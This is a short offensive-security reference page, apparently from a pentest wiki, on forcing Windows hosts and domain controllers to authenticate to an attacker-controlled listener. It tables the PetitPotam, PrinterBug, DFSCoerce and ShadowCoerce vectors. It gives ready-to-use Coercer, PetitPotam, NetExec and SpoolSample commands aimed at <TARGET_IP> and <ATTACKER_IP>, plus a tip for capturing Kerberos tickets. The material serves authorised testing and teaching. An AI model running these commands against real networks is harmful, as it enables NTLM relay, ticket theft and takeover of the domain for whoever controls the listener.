# Authentication Coercion

Force a target Windows host or Domain Controller to authenticate outbound to an attacker-controlled listener (for [Unconstrained Delegation](../kerberos-delegations/unconstrained.md), [NTLM Relay](poisoning-and-relay.md), or [AD CS ESC8](../ad-cs/esc6-esc8.md)).

---

## Common Coercion Vectors

| Technique | Protocol / Pipe | Notes |
| :--- | :--- | :--- |
| **PetitPotam** | MS-EFSRPC (`\pipe\efsrpc`, `\pipe\lsarpc`) | Unauthenticated on unpatched DCs; authenticated otherwise |
| **PrinterBug / SpoolSample** | MS-RPRN (`\pipe\spoolss`) | Requires valid domain creds + Print Spooler running |
| **DFSCoerce** | MS-DFSNM (`\pipe\netdfs`) | Requires valid domain creds |
| **ShadowCoerce** | MS-FSRVP (`\pipe\FssagentRpc`) | Useful on file servers with VSS |

{% tabs %}
{% tab title="Linux (Coercer / PetitPotam)" %}
```bash
# Coercer: automatically scans & triggers all available RPC coercion methods
coercer coerce -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -t <TARGET_IP> -l <ATTACKER_IP>

# PetitPotam standalone
python3 PetitPotam.py -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> <ATTACKER_IP> <TARGET_IP>

# PrinterBug via NetExec
nxc smb <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M coerce_plus -o LISTENER=<ATTACKER_IP>
```
{% endtab %}
{% tab title="Windows (SpoolSample / SharpPetitPotam)" %}
```cmd
# PrinterBug (SpoolSample)
SpoolSample.exe <TARGET_FQDN> <LISTENER_FQDN_OR_IP>

# PetitPotam (C#)
PetitPotam.exe <LISTENER_IP> <TARGET_IP>
```
{% endtab %}
{% endtabs %}

{% hint style="info" %}
For **Kerberos** coercion (e.g., harvesting a DC TGT on an Unconstrained Delegation host), pass a **hostname/FQDN** as the listener (or register a DNS record via `dnstool.py`), not a raw IP address—otherwise Windows falls back to NTLM.
{% endhint %}

